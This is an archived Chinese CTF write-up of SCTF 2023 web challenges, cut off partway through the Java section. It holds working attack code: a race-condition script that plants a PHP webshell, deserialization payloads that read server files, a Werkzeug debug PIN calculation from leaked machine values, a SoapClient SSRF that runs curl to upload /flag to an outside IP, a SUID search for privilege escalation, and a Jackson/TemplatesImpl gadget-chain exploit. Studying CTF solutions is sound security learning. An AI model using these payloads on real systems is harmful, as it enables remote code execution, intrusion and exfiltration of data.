---
title: sctf
author: 1llustrious
blog_name: 光辉的blog啦~~
blog_url: https://1llustrious.github.io/
source_url: https://1llustrious.github.io/2023/12/02/sctf
published_at: '2023-12-02'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- WP
- 复现
- CTF
summary: 算 pin 码 ctfshow801 回到题目 总结 hellojava 熟悉 jackson 回到题目 坑点 aliyunbapassit FUMO_backdoor 复制 flag 写 session 读 flag~ Monitor
  import check 路由 flag 路由 SycServer readfil...
license: 版权归原作者所有
content_hash: sha256:f1cb1e9c864a9874d64b5c3274f994e22ef376846bed2c90ce1e7d8091f8cd0f
---

> **原文标题**：sctf
> **作者 / 博客**：1llustrious（[光辉的blog啦~~](https://1llustrious.github.io/)）
> **原文链接**：<https://1llustrious.github.io/2023/12/02/sctf>
> **发布日期**：2023-12-02 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

- [算 pin 码](#%E7%AE%97pin%E7%A0%81)
  - [ctfshow801](#ctfshow801)
  - [回到题目](#%E5%9B%9E%E5%88%B0%E9%A2%98%E7%9B%AE)
  - [总结](#%E6%80%BB%E7%BB%93)
- [hellojava](#hellojava)
  - [熟悉 jackson](#%E7%86%9F%E6%82%89jackson)
  - [回到题目](#%E5%9B%9E%E5%88%B0%E9%A2%98%E7%9B%AE-1)
  - [坑点](#%E5%9D%91%E7%82%B9)
  - [aliyunbapassit](#aliyunbapassit)
- [FUMO_backdoor](#fumo_backdoor)
  - [复制 flag](#%E5%A4%8D%E5%88%B6flag)
  - [写 session](#%E5%86%99session)
  - [读 flag~](#%E8%AF%BBflag~)
- [Monitor](#monitor)
  - [import](#import)
  - [check 路由](#check%E8%B7%AF%E7%94%B1)
  - [flag 路由](#flag%E8%B7%AF%E7%94%B1)
- [SycServer](#sycserver)
  - [readfile 路由](#readfile%E8%B7%AF%E7%94%B1)
  - [file-unachive](#file-unachive)
  - [admin 路由](#admin%E8%B7%AF%E7%94%B1)
- [easyChek1n](#easychek1n)

<https://xz.aliyun.com/t/2553#toc-2>

ppy
传 session，条件竞争才能跑出来。
直接网上搜一个双线程改一下。

```java
import threading

import requests
# import io
# import threading

url = "http://192.168.229.132/include.php"
data = {'PHP_SESSION_UPLOAD_PROGRESS': "<?php $f = fopen('3.php','w');fwrite($f,'<?php $cmd = 123;eval($_POST[$cmd]);?>');?>"}
xiao = "xiao"
files = {"1.jpg": "12323131231"}
cookies = {'PHPSESSID': xiao}
session = requests.session()

def read():
    while True:
        r = session.post(url, data=data, files=files, cookies=cookies)
    	print(r.text)

def write():
    while True:
        new_url = url + "?file=" + "../Extensions/tmp/tmp/sess_" + xiao
        r1 = session.get(new_url)
        if "upload_progress_" in r.text:
            print("上传成功")
            break

if __name__ == "__main__":
    t1 = threading.Thread(target=read)
    t2 = threading.Thread(target=write)
    t1.start()
    t2.start()

```

此后只用在 read 改 data 即可，files 和 PHP_SESSION_UPLOAD_PROGRESS 别动。
先读个源码，返回个 html 代码，放入文件显示。

```java
<?php
    error_reporting(0);
    if(!isset($_SESSION)){
        die('Session not started');
    }
    highlight_file(__FILE__);
    $type = $_SESSION['type'];
    $properties = $_SESSION['properties'];
    echo urlencode($_POST['data']);
    extract(unserialize($_POST['data']));
    if(is_string($properties)&&unserialize(urldecode($properties))){
    $object = unserialize(urldecode($properties));
    $object -> sctf();
    exit();
    } else if(is_array($properties)){
        $object = new $type($properties[0],$properties[1]);
    } else {
        $object = file_get_contents('http://127.0.0.1:5000/'.$properties);
    }
    echo "this is the object: $object <br>";

?>
```

只需要传入 data 数组就可以实现 type 和 properties 的变量覆盖了。
找 flag

```java
<?php

$data = array(
    'type' => 'GlobIterator',
        'properties' => array("/*flag*","1"
    )
);
$serialized_data = serialize($data);
$a=unserialize($serialized_data);
var_dump($a);
echo $serialized_data;
```

```java
import threading

import requests

# import io
# import threading

url = "http://115.239.215.75:8081/"
data = {
    'PHP_SESSION_UPLOAD_PROGRESS': "22","data":'a:2:{s:4:"type";s:12:"GlobIterator";s:10:"properties";a:2:{i:0;s:7:"/*flag*";i:1;s:1:"1";}}'}
xiao = "xiao"
files = {"1.jpg": "12323131231"}
cookies = {'PHPSESSID': xiao}
session = requests.session()

def read():
    while True:
        res = session.post(url, data=data,files=files, cookies=cookies)
        print(res.text)

def write():
    while True:
        new_url = url + "?file=" + "../Extensions/tmp/tmp/sess_" + xiao
        r = session.get(new_url)
        if "upload_progress_" in r.text:
            print(r.text)
            break

if __name__ == "__main__":
    t1 = threading.Thread(target=read)
    t2 = threading.Thread(target=write)
    t1.start()
    t2.start()
```

flag 在 /flag
 [提示 app.py](http://xn--app-v96f885g.py)

```java
<?php

$data = array(
    'type' => 'GlobIterator',
        'properties' => array("/usr/lib/python3.8/site-packages/flask/app*","0"
    )
);
$serialized_data = serialize($data);
$a=unserialize($serialized_data);
var_dump($a);
echo $serialized_data;
```

拿源码

```java
<?php

$data = array(
    'type' => 'SplFileObject',
        'properties' => array("php://filter/convert.base64-encode/resource=/usr/lib/python3.8/site-packages/flask/app.py","r"
    )
);
$serialized_data = serialize($data);
$a=unserialize($serialized_data);
var_dump($a);
echo $serialized_data;
```

2000 行代码，恐怖如斯。

# 算 pin 码

werkzurg/debug/init.py
听师傅说这道题有算 pin 码的操作，趁着这个机会，把算 pin 先学一下。
简而言之，就是 flask 开启了 debug 模式，会生成一个密码，使用这个密码就能任意代码执行了。
而这个生成 pin 码也有个流程，可以在 pycahrm 的源码分析。

```java
def pin(self) -> t.Optional[str]:
       if not hasattr(self, "_pin"):
           pin_cookie = get_pin_and_cookie_name(self.app)
           self._pin, self._pin_cookie = pin_cookie  # type: ignore
       return self._pin
```

```java
def get_pin_and_cookie_name(
    app: "WSGIApplication",
) -> t.Union[t.Tuple[str, str], t.Tuple[None, None]]:
    """Given an application object this returns a semi-stable 9 digit pin
    code and a random key.  The hope is that this is stable between
    restarts to not make debugging particularly frustrating.  If the pin
    was forcefully disabled this returns `None`.

    Second item in the resulting tuple is the cookie name for remembering.
    """
    pin = os.environ.get("WERKZEUG_DEBUG_PIN")
    rv = None
    num = None

    # Pin was explicitly disabled
    if pin == "off":
        return None, None

    # Pin was provided explicitly
    if pin is not None and pin.replace("-", "").isdecimal():
        # If there are separators in the pin, return it directly
        if "-" in pin:
            rv = pin
        else:
            num = pin

    modname = getattr(app, "__module__", t.cast(object, app).__class__.__module__)
    username: t.Optional[str]

    try:
        # getuser imports the pwd module, which does not exist in Google
        # App Engine. It may also raise a KeyError if the UID does not
        # have a username, such as in Docker.
        username = getpass.getuser()
    except (ImportError, KeyError):
        username = None

    mod = sys.modules.get(modname)

    # This information only exists to make the cookie unique on the
    # computer, not as a security feature.
    probably_public_bits = [
        username,
        modname,
        getattr(app, "__name__", type(app).__name__),
        getattr(mod, "__file__", None),
    ]

    # This information is here to make it harder for an attacker to
    # guess the cookie name.  They are unlikely to be contained anywhere
    # within the unauthenticated debug page.
    private_bits = [str(uuid.getnode()), get_machine_id()]

    h = hashlib.sha1()
    for bit in chain(probably_public_bits, private_bits):
        if not bit:
            continue
        if isinstance(bit, str):
            bit = bit.encode("utf-8")
        h.update(bit)
    h.update(b"cookiesalt")

    cookie_name = f"__wzd{h.hexdigest()[:20]}"

    # If we need to generate a pin we salt it a bit more so that we don't
    # end up with the same value and generate out 9 digits
    if num is None:
        h.update(b"pinsalt")
        num = f"{int(h.hexdigest(), 16):09d}"[:9]

    # Format the pincode in groups of digits for easier remembering if
    # we don't have a result yet.
    if rv is None:
        for group_size in 5, 4, 3:
            if len(num) % group_size == 0:
                rv = "-".join(
                    num[x : x + group_size].rjust(group_size, "0")
                    for x in range(0, len(num), group_size)
                )
                break
        else:
            rv = num

    return rv, cookie_name
```

rv 就是 pin 码
重点看

```java
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode("utf-8")
    h.update(bit)
h.update(b"cookiesalt")
```

引入了两张表

```java
probably_public_bits = [
        username,
        modname,
        getattr(app, "__name__", type(app).__name__),
        getattr(mod, "__file__", None),
    ]

private_bits = [str(uuid.getnode()), get_machine_id()]
```

结合 debug 的变量信息做分析
username 就是启动 flask 的用户。
modnane 一般为 flask.app
getattr(app, ‘**name**’, getattr(app.**class**, ‘**name**’)) 为 Flask.
getattr(mod, ‘**file**’, None) 为 flask 目录下的一个 app.py 的绝对路径.
uuid.getnode () 就是当前电脑的 MAC 地址，str (uuid.getnode ()) 则是 mac 地址的十进制表达式。
getmachine_id

```python
def get_machine_id() -> t.Optional[t.Union[str, bytes]]:
    global _machine_id

    if _machine_id is not None:
        return _machine_id

        def _generate() -> t.Optional[t.Union[str, bytes]]:
            linux = b""

        # machine-id is stable across boots, boot_id is not.
        for filename in "/etc/machine-id", "/proc/sys/kernel/random/boot_id":
            try:
                with open(filename, "rb") as f:
                    value = f.readline().strip()
            except OSError:
                continue

            if value:
                linux += value
                break

                # Containers share the same machine id, add some cgroup
                # information. This is used outside containers too but should be
        # relatively stable across boots.
        try:
            with open("/proc/self/cgroup", "rb") as f:
                linux += f.readline().strip().rpartition(b"/")[2]
        except OSError:
            pass

        if linux:
            return linux

        # On OS X, use ioreg to get the computer's serial number.
        try:
            # subprocess may not be available, e.g. Google App Engine
            # https://github.com/pallets/werkzeug/issues/925
            from subprocess import Popen, PIPE

            dump = Popen(
                ["ioreg", "-c", "IOPlatformExpertDevice", "-d", "2"], stdout=PIPE
            ).communicate()[0]
            match = re.search(b'"serial-number" = <([^>]+)', dump)

            if match is not None:
                return match.group(1)
        except (OSError, ImportError):
            pass

        # On Windows, use winreg to get the machine guid.
        if sys.platform == "win32":
            import winreg

            try:
                with winreg.OpenKey(
                    winreg.HKEY_LOCAL_MACHINE,
                    "SOFTWARE\\Microsoft\\Cryptography",
                    0,
                    winreg.KEY_READ | winreg.KEY_WOW64_64KEY,
                ) as rk:
                    guid: t.Union[str, bytes]
                    guid_type: int
                    guid, guid_type = winreg.QueryValueEx(rk, "MachineGuid")

                    if guid_type == winreg.REG_SZ:
                        return guid.encode("utf-8")

                    return guid
            except OSError:
                pass

        return None

    _machine_id = _generate()
    return _machine_id
```

会读 etc/machine 或 /proc/sys/kernel/random/boot_i 的值，然后还会读 /proc/self/cgroup 里面的内容。二者进行一个拼接。

## ctfshow801

通过读各种文件：

```python
/usr/local/lib/python3.8/site-packages/flask/app.py
2485377569947
26657bfd-2d70-45fa-97b3-99462feda8931a000beba489f5f923a435f4066ef2d5c61bc5f772d82f2f4e2905e2bf62a346
```

```python
986-811-716
__wzd572dec175b8e0289b637
```

## 回到题目

开始撸信息。
读 etc/passwd, 一般用户信息都会存储在这里
/etc/shadow: 这个文件存储了用户的加密密码和密码相关的信息，如密码哈希值、密码过期时间、账户锁定状态等。由于包含敏感信息，通常只有特权用户（如 root）才能读取和修改该文件

```python
root:x:0:0:root:/root:/bin/ash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
man:x:13:15:man:/usr/man:/sbin/nologin
postmaster:x:14:12:postmaster:/var/mail:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
at:x:25:25:at:/var/spool/cron/atjobs:/sbin/nologin
squid:x:31:31:Squid:/var/cache/squid:/sbin/nologin
xfs:x:33:33:X Font Server:/etc/X11/fs:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
cyrus:x:85:12::/usr/cyrus:/sbin/nologin
vpopmail:x:89:89::/var/vpopmail:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
smmsp:x:209:209:smmsp:/var/spool/mqueue:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
catchlog:x:100:101:catchlog:/:/bin/false
apache:x:1000:1000::/srv/www:/bin/bash
app:x:1001:1001::/home/app:/bin/ash
```

读 /sys/class/net/eth0/address

```python
02:42:ac:13:00:02
2485378023426
```

转个十六进制。
读 /proc/self/cgroup

```python
12:devices:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
11:net_cls,net_prio:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
10:rdma:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
9:memory:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
8:freezer:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
7:cpu,cpuacct:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
6:hugetlb:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
5:perf_event:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
4:blkio:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
3:cpuset:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
2:pids:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
1:name=systemd:/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
0::/docker/96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687
```

读 /proc/sys/kernel/random/boot_id

```python
349b3354-f67f-4438-b395-4fbc01171fdd
```

最终得到如下配置：

```python
probably_public_bits = [
        "app",#/etc/passwd
        "flask.app",#默认
        "Flask",#默认
        '/usr/lib/python3.8/site-packages/flask/app.py' ,#一个路径信息
    ]

private_bits = [
    "2485378023426", #/sys/class/net/eth0/address 十六进制转十进制
       "349b3354-f67f-4438-b395-4fbc01171fdd96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687"
]#读取/proc/sys/kernel/random/boot_id和/proc/self/cgroup拼接而成
```

再将源码部分改动

```python
import hashlib
from itertools import chain

probably_public_bits = [
        "app",#/etc/passwd
        "flask.app",#默认
        "Flask",#默认
        '/usr/lib/python3.8/site-packages/flask/app.py' ,#一个路径信息
    ]

private_bits = [
    "2485378023426", #/sys/class/net/eth0/address 十六进制转十进制
       "349b3354-f67f-4438-b395-4fbc01171fdd96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687"
]#读取/proc/sys/kernel/random/boot_id和/proc/self/cgroup拼接而成
h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode("utf-8")
    h.update(bit)
h.update(b"cookiesalt")

cookie_name = f"__wzd{h.hexdigest()[:20]}"

# If we need to generate a pin we salt it a bit more so that we don't
# end up with the same value and generate out 9 digits
num = None
if num is None:
    h.update(b"pinsalt")
    num = f"{int(h.hexdigest(), 16):09d}"[:9]

# Format the pincode in groups of digits for easier remembering if
# we don't have a result yet.
rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = "-".join(
                num[x: x + group_size].rjust(group_size, "0")
                for x in range(0, len(num), group_size)
            )
            break
    else:
        rv = num

print(rv)
print(cookie_name)
```

```python
121-260-582
__wzdb2a60e2b19822632a67c
```

拿到以后，就可以打一个 soapclient 原生类的 ssrf 了。

```python
<?php
$a=new SoapClient(null,array('location' => "http://127.0.0.1:5000/console?&__debugger__=yes&cmd=__import__(%27os%27).popen(%27curl%2043.143.192.19%3A1145%20-T%20/flag%27)&frm=0&s=DhOJxtvMXCtezvKtqaK9",'user_agent'=>"shanghe\r\n". "Cookie: __wzdb2a60e2b19822632a67c=1687115222|11b8517fb9fb\r\n",'uri' => "http://127.0.0.1:5000"));
$b=array("type"=>"awd","properties"=>urlencode(serialize($a)));
echo (serialize($b));
```

```python
import threading

import requests

# import io
# import threading

url = "http://115.239.215.75:8081/"
data = {
    'PHP_SESSION_UPLOAD_PROGRESS': "22","data":'a:2:{s:4:"type";s:3:"awd";s:10:"properties";s:567:"O%3A10%3A%22SoapClient%22%3A5%3A%7Bs%3A3%3A%22uri%22%3Bs%3A21%3A%22http%3A%2F%2F127.0.0.1%3A5000%22%3Bs%3A8%3A%22location%22%3Bs%3A155%3A%22http%3A%2F%2F127.0.0.1%3A5000%2Fconsole%3F%26__debugger__%3Dyes%26cmd%3D__import__%28%2527os%2527%29.popen%28%2527curl%252043.143.192.19%253A1145%2520-T%2520%2Fflag%2527%29%26frm%3D0%26s%3DDhOJxtvMXCtezvKtqaK9%22%3Bs%3A15%3A%22_stream_context%22%3Bi%3A0%3Bs%3A11%3A%22_user_agent%22%3Bs%3A68%3A%22shanghe%0D%0ACookie%3A+__wzdb2a60e2b19822632a67c%3D1687115222%7C11b8517fb9fb%0D%0A%22%3Bs%3A13%3A%22_soap_version%22%3Bi%3A1%3B%7D";}'}
xiao = "xiao"
files = {"1.jpg": "12323131231"}
cookies = {'PHPSESSID': xiao}
session = requests.session()

def read():
    while True:
        res = session.post(url, data=data,files=files, cookies=cookies)
        print(res.text)

def write():
    while True:
        new_url = url + "?file=" + "../Extensions/tmp/tmp/sess_" + xiao
        r = session.get(new_url)
        if "upload_progress_" in r.text:
            print(r.text)
            break

if __name__ == "__main__":
    t1 = threading.Thread(target=read)
    t2 = threading.Thread(target=write)
    t1.start()
    t2.start()
```

cookie 值的获取：
在源码改

```python
Myprobably_public_bits=[
        "app",#/etc/passwd
        "flask.app",#默认
        "Flask",#默认
        '/usr/lib/python3.8/site-packages/flask/app.py' ,#一个路径信息
    ]
    Myprivate_bits=  [
    "2485378023426", #/sys/class/net/eth0/address 十六进制转十进制
       "349b3354-f67f-4438-b395-4fbc01171fdd96f7c71c69a673768993cd951fedeee8e33246ccc0513312f4c82152bf68c687"
]
    for bit in chain(Myprobably_public_bits, Myprivate_bits):
```

本地开启

```python
from flask import Flask
app = Flask(__name__)

@app.route("/")
def hello():
    return 'hello world!'

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5555, debug=True)
```

再访问 console，输入对应的 pin, 拿到 cookie。

```javascript
find / -perm -u=s -type f 2>/dev/null
```

提权
至于 secret，题目给了个 file_get_contents。
直接读取 console 会给 secret。
至此所有内容就完毕了。

## 总结

这题目基本上完全涉及我的盲区，复现出来花了很多时间。不过学到了很多东西。

# hellojava

<https://xz.aliyun.com/t/12509>

参考这篇文章，先梳理一下链子。

## 熟悉 jackson

在 jackson 中将对象序列化成一个 json 串主要是使用的 ObjectMapper#writeValueAsString 方法

```python
public String writeValueAsString(Object value) throws JsonProcessingException {
       SegmentedStringWriter sw = new SegmentedStringWriter(this._jsonFactory._getBufferRecycler());

       try {
           this._writeValueAndClose(this.createGenerator((Writer)sw), value);
       } catch (JsonProcessingException var4) {
           throw var4;
       } catch (IOException var5) {
           throw JsonMappingException.fromUnexpectedIOE(var5);
       }

       return sw.getAndClear();
   }
```

在调用这个方法的过程中会调用 getter 方法，这可太好了，getoutproperties 是我们想要的恶意方法。

借用一下师傅的调用栈

```python
serializeAsField:689, BeanPropertyWriter (com.fasterxml.jackson.databind.ser)
serializeFields:774, BeanSerializerBase (com.fasterxml.jackson.databind.ser.std)
serialize:178, BeanSerializer (com.fasterxml.jackson.databind.ser)
_serialize:480, DefaultSerializerProvider (com.fasterxml.jackson.databind.ser)
serializeValue:319, DefaultSerializerProvider (com.fasterxml.jackson.databind.ser)
_writeValueAndClose:4568, ObjectMapper (com.fasterxml.jackson.databind)
writeValueAsString:3821, ObjectMapper (com.fasterxml.jackson.databind)
```

几个关键方法：
defaultserializervalue:serializeValue

```python
public void serializeValue(JsonGenerator gen, Object value) throws IOException
    {
        _generator = gen;
        if (value == null) {
            _serializeNull(gen);
            return;
        }
        final Class<?> cls = value.getClass();
        // true, since we do want to cache root-level typed serializers (ditto for null property)
        final JsonSerializer<Object> ser = findTypedValueSerializer(cls, true, null);
        PropertyName rootName = _config.getFullRootName();
        if (rootName == null) { // not explicitly specified
            if (_config.isEnabled(SerializationFeature.WRAP_ROOT_VALUE)) {
                _serialize(gen, value, ser, _config.findRootName(cls));
                return;
            }
        } else if (!rootName.isEmpty()) {
            _serialize(gen, value, ser, rootName);
            return;
        }
        _serialize(gen, value, ser);
    }
```

这里调用一个 findTypedValueSerializer，根据传入的类，找到对应的 serializer，这里传入了一个 POJO 对象，所以会调用 beanserializer。

## 回到题目

打一个 tostring 链，
看 BadAttributeValueExpException

```python
private void readObject(ObjectInputStream ois) throws IOException, ClassNotFoundException {
        ObjectInputStream.GetField gf = ois.readFields();
        Object valObj = gf.get("val", null);

        if (valObj == null) {
            val = null;
        } else if (valObj instanceof String) {
            val= valObj;
        } else if (System.getSecurityManager() == null
                || valObj instanceof Long
                || valObj instanceof Integer
                || valObj instanceof Float
                || valObj instanceof Double
                || valObj instanceof Byte
                || valObj instanceof Short
                || valObj instanceof Boolean) {
            val = valObj.toString();
        } else { // the serialized object is from a version without JDK-8019292 fix
            val = System.identityHashCode(valObj) + "@" + valObj.getClass().getName();
        }
    }
 }
```

toString 方法，这里要调用 basejsonnode 的这个方法，给其赋值。
反射修改

```python
BadAttributeValueExpException exp = new BadAttributeValueExpException(null);
        Field val = Class.forName("javax.management.BadAttributeValueExpException").getDeclaredField("val");
        val.setAccessible(true);
        val.set(exp,jsonNodes);
```

跟进 toString

```java
public String toString() {
    return InternalNodeMapper.nodeToString(this);
}
```

```java
public static String nodeToString(JsonNode n) {
try {
    return STD_WRITER.writeValueAsString(n);
} catch (IOException e) { // should never occur
    throw new RuntimeException(e);
}
}
```

关键方法

```java
public String writeValueAsString(Object value)
        throws JsonProcessingException
    {
        // alas, we have to pull the recycler directly here...
        SegmentedStringWriter sw = new SegmentedStringWriter(_generatorFactory._getBufferRecycler());
        try {
            _writeValueAndClose(createGenerator(sw), value);
        } catch (JsonProcessingException e) {
            throw e;
        } catch (IOException e) { // shouldn't really happen, but is declared as possibility so:
            throw JsonMappingException.fromUnexpectedIOE(e);
        }
        return sw.getAndClear();
    }
```

跟进_writeValueAndClose

```java
protected final void _writeValueAndClose(JsonGenerator gen, Object value) throws IOException
    {
        if (_config.isEnabled(SerializationFeature.CLOSE_CLOSEABLE) && (value instanceof Closeable)) {
            _writeCloseable(gen, value);
            return;
        }
        try {
            _prefetch.serialize(gen, value, _serializerProvider());
        } catch (Exception e) {
            ClassUtil.closeOnFailAndThrowAsIOE(gen, e);
            return;
        }
        gen.close();
    }
```

一路跟进 serialize，

```java
public void serializeValue(JsonGenerator gen, Object value) throws IOException
   {
       _generator = gen;
       if (value == null) {
           _serializeNull(gen);
           return;
       }
       final Class<?> cls = value.getClass();
       // true, since we do want to cache root-level typed serializers (ditto for null property)
       final JsonSerializer<Object> ser = findTypedValueSerializer(cls, true, null);
       PropertyName rootName = _config.getFullRootName();
       if (rootName == null) { // not explicitly specified
           if (_config.isEnabled(SerializationFeature.WRAP_ROOT_VALUE)) {
               _serialize(gen, value, ser, _config.findRootName(cls));
               return;
           }
       } else if (!rootName.isEmpty()) {
           _serialize(gen, value, ser, rootName);
           return;
       }
       _serialize(gen, value, ser);
   }
```

最后调用个_serialize，再一路跟进去

```java
public final void serialize(JsonGenerator gen, SerializerProvider ctxt) throws IOException
    {
        if (_value == null) {
            ctxt.defaultSerializeNull(gen);
        } else if (_value instanceof JsonSerializable) {
            ((JsonSerializable) _value).serialize(gen, ctxt);
        } else {
            // 25-May-2018, tatu: [databind#1991] do not call via generator but through context;
            //    this to preserve contextual information
            ctxt.defaultSerializeValue(_value, gen);
        }
    }
```

```java
public final void serialize(Object bean, JsonGenerator gen, SerializerProvider provider)
        throws IOException
    {
        if (_objectIdWriter != null) {
            gen.setCurrentValue(bean); // [databind#631]
            _serializeWithObjectId(bean, gen, provider, true);
            return;
        }
        gen.writeStartObject(bean);
        if (_propertyFilterId != null) {
            serializeFieldsFiltered(bean, gen, provider);
        } else {
            serializeFields(bean, gen, provider);
        }
        gen.writeEndObject();
    }
```

这里就是到了 beanserializer 了，再跟进

```java
protected void serializeFields(Object bean, JsonGenerator gen, SerializerProvider provider)
        throws IOException
    {
        final BeanPropertyWriter[] props;
        if (_filteredProps != null && provider.getActiveView() != null) {
            props = _filteredProps;
        } else {
            props = _props;
        }
        int i = 0;
        try {
            for (final int len = props.length; i < len; ++i) {
                BeanPropertyWriter prop = props[i];
                if (prop != null) { // can have nulls in filtered list
                    prop.serializeAsField(bean, gen, provider);
                }
            }
            if (_anyGetterWriter != null) {
                _anyGetterWriter.getAndSerialize(bean, gen, provider);
            }
        } catch (Exception e) {
            String name = (i == props.length) ? "[anySetter]" : props[i].getName();
            wrapAndThrow(provider, e, bean, name);
        } catch (StackOverflowError e) {
            // 04-Sep-2009, tatu: Dealing with this is tricky, since we don't have many
            //   stack frames to spare... just one or two; can't make many calls.

            // 10-Dec-2015, tatu: and due to above, avoid "from" method, call ctor directly:
            //JsonMappingException mapE = JsonMappingException.from(gen, "Infinite recursion (StackOverflowError)", e);
            DatabindException mapE = new JsonMappingException(gen, "Infinite recursion (StackOverflowError)", e);

            String name = (i == props.length) ? "[anySetter]" : props[i].getName();
            mapE.prependPath(bean, name);
            throw mapE;
        }
    }
```

```java
public void serializeAsField(Object bean, JsonGenerator gen,
            SerializerProvider prov) throws Exception {
        // inlined 'get()'
        final Object value = (_accessorMethod == null) ? _field.get(bean)
                : _accessorMethod.invoke(bean, (Object[]) null);

```

这有个反射触发 invoke 方法。
来到了

```java
public synchronized Properties getOutputProperties() {
        try {
            return newTransformer().getOutputProperties();
        }
        catch (TransformerConfigurationException e) {
            return null;
        }
    }
```

之后就是打一个字节加载恶意类了。
payload 如下构造：

```java
import com.fasterxml.jackson.databind.node.POJONode;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import com.fasterxml.jackson.databind.node.BaseJsonNode;
import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;

public class exp {
    public static void main(String[] args)throws Exception{
        ClassPool classPool = ClassPool.getDefault();
        CtClass ctClass = classPool.get(evilref.class.getName());

//        CtClass superClass = classPool.get(AbstractTranslet.class.getName());
//        ctClass.setSuperclass(superClass);
//
//        CtConstructor constructor = new CtConstructor(new CtClass[]{},ctClass);
//
//        constructor.setBody("Runtime.getRuntime().exec(\"calc\");");
//
//        ctClass.addConstructor(constructor);

        byte[] code = ctClass.toBytecode();
        //byte[][] codes = new byte[][]{code};
        TemplatesImpl templates = new TemplatesImpl();

        ref(templates, "_bytecodes", new byte[][]{code});
        ref(templates, "_name", "shanghe");
        ref(templates, "_tfactory", new TransformerFactoryImpl());

        POJONode jsonNodes = new POJONode(templates);
        BadAttributeValueExpException exp = new BadAttributeValueExpException(null);
        Field val = Class.forName("javax.management.BadAttributeValueExpException").getDeclaredField("val");
        val.setAccessible(true);
        val.set(exp,jsonNodes);

        serialize_func.serialize(exp);
        WriteToFileExample(serialize_func.encryptToBase64("ser.bin"));

    }

        public static void WriteToFileExample(String args) {
            String content = "这是要写入文件的字符串内容";

            try {
                BufferedWriter writer = new BufferedWriter(new FileWriter("output.txt"));
                writer.write(args);
                writer.close();
                System.out.println("字符串已成功写入文件。");
            } catch (IOException e) {
                System.out.println("写入文件时发生错误：" + e.getMessage());
            }
    }
    public  static void ref(Object obj,String field,Object value) throws NoSuchFieldException, IllegalAccessException {

        Field reffield = obj.getClass().getDeclaredField(field);
        reffield.setAccessible(true);
        reffield.set(obj,value);

    }
    public static String serial(Object o) throws IOException, NoSuchFieldException{
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);

        oos.writeObject(o);
        oos.close();
        String base64String = Base64.getEncoder().encodeToString(baos.toByteArray());
        return base64String;
    }
    public static void deserial(String data) throws Exception {
        byte[] base64decodedBytes = Base64.getDecoder().decode(data);
        ByteArrayInputStream bais = new ByteArrayInputStream(base64decodedBytes);
        ObjectInputStream ois = new ObjectInputStream(bais);
        ois.readObject();
        ois.close();
    }
}
```

看一下路由，他这个 param 参数是直接获取 body 的，不带键。
hackbar 搞不定，用 python 浅浅发送一下

```java
import requests

url = "http://127.0.0.1:2222/Hello/eyIiOnRydWUsImJhc2U2NENvZGUiOiJBQUFBQUFBQSJ9"

